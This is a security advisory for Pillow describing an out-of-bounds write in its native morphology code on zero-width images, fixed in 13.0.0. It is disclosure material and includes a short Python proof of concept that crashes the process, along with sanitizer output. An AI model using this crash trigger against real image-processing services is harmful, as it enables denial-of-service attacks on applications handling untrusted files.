---
id: "ghsa-58r4-6rv3-gfh8"
title: "GHSA-58r4-6rv3-gfh8: Pillow: Out-of-bounds access in _imagingmorph on a zero-width image"
aliases:
  - "GHSA-58r4-6rv3-gfh8"
  - "CVE-2026-112397"
order: 79738979
ghsa:
  id: "GHSA-58r4-6rv3-gfh8"
  severity: "HIGH"
  published: "2026-10-20T20:56:22Z"
  modified: "2026-10-20T20:56:22Z"
  ecosystems:
    - "PyPI"
  packages:
    - "Pillow"
  cwes:
    - "CWE-787"
---

# GHSA-58r4-6rv3-gfh8: Pillow: Out-of-bounds access in \_imagingmorph on a zero-width image

| Field | Value |
| --- | --- |
| Advisory | GHSA-58r4-6rv3-gfh8 |
| Aliases | CVE-2026-112397 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-787](https://cwe.mitre.org/data/definitions/787.html) |
| Published | 2026-10-20T20:56:22Z |
| Modified | 2026-10-20T20:56:22Z |
| Reviewed by GitHub | 2026-10-20T20:56:22Z |
| Published by NVD | 2026-10-19T22:17:06Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | Pillow | introduced 0, fixed 13.0.0 | \<= 12.3.0 |

## Details

##### Summary
A PPM or PGM file can declare a width of 0, which Pillow accepts, producing an image of size `(0, N)`. Passing that image to `ImageMorph.MorphOp.apply()` makes the native morphology code index a row buffer at `outrow[width - 1]`, which is `outrow[-1]` when the width is 0. The process crashes.

##### Details
The PPM parser reads width and height with no lower-bound check:

- `src/PIL/PpmImagePlugin.py:119`

The native `apply()` writes the row edges with no guard that the width is positive:

- `src/_imagingmorph.c:81` sets `outrow[0] = outrow[width - 1] = 0;`

`match()` and `get_on_pixels()` use the same edge-indexing pattern.

##### PoC
```python
from PIL import Image, ImageMorph

# A width-0 image (also producible from a crafted PPM header). apply() indexes
# outrow[width - 1] == outrow[-1] in native code.
im = Image.new("L", (0, 5))
ImageMorph.MorphOp(op_name="dilation4").apply(im)
```

Run it:
```
$ python 03_poc.py
Segmentation fault (core dumped)
```

Observed on a source build of commit `3e2ab96`.

Under AddressSanitizer:
```
==ERROR: AddressSanitizer: SEGV on unknown address (pc ... in apply)
    #0 apply   src/_imagingmorph.c:81
SUMMARY: AddressSanitizer: SEGV src/_imagingmorph.c:81 in apply
```
With width 0 the `outrow[width - 1]` write lands on an unmapped page, so it surfaces as a SEGV pinned to the edge-write line rather than a redzone overflow.

##### Impact
Out-of-bounds write in a C extension. Affects any application that runs a morphology operation on an image opened from untrusted input. Result is a crash and possible memory corruption.

## References

- WEB: <https://github.com/python-pillow/Pillow/security/advisories/GHSA-58r4-6rv3-gfh8>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-112397>
- WEB: <https://github.com/python-pillow/Pillow/commit/18f7c0dfee93063c51db6ed0ca8c4da2999dcb64>
- PACKAGE: <https://github.com/python-pillow/Pillow>
- WEB: <https://github.com/python-pillow/Pillow/releases/tag/13.0.0>
